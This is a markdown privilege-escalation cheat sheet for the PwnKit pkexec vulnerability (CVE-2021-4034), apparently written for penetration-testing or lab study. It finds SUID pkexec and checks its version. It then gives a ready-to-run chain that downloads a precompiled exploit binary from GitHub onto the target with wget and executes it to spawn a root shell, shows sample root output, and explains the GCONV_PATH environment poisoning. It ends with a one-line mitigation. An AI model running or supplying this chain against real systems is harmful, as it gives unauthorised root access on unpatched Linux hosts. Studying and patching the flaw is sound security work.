# SUID PrivEsc: pkexec

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep pkexec
```

Expected output:
```text
/usr/bin/pkexec
```
```bash
# verify pkexec is on the vulnarable version
/usr/bin/pkexec --version
```

expected output:
```text
pkexec version 0.105 <-- the version is a dependency for it to work:
# • First vulnerable version: 0.92
# • Last vulnerable version: 0.120
# • First patched version: 0.121
```

# 2. Exploitation
the exploit command chain:

we will use a very known CVE called PwnKit (CVE-2021-4034) that will perform the exploit's binary manipulation.
```bash
# on your target machine - download the pre-compiled exploit
wget https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -O PwnKit

# make it executable
chmod +x PwnKit

# run the exploit
./PwnKit
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:
```bash
normalwww-datashell:/$ ./PwnKit      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Command chain breakdown
Breaking down the command chain:

*   **`wget https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -O PwnKit`** -> download the PwnKit exploit CVE binary
*   **`chmod +x PwnKit`** -> make the binary executable
*   **`./PwnKit`** -> execute the privesc exploit binary to get a root shell

3. Why it works
Breaking down the technical flaw:

The Vulnerability (CVE-2021-4034): pkexec is a SUID root program. If it is called with zero arguments (argc == 0), it fails to validate the environment variables properly.

The Environment Poisoning: The exploit forces pkexec to read environment variables as command-line arguments. It injects a malicious variable called GCONV_PATH.

The Execution: GCONV_PATH tells the system where to find character encoding modules. The exploit points this to a malicious .so (shared object) file.

Root Shell: Because pkexec is running with SUID root privileges, it loads the attacker's malicious .so file as root, instantly executing the code and spawning a root shell.

# 4. Mitigation (How to fix it)

Remove the SUID bit:
```bash
chmod u-s /usr/bin/pkexec
```
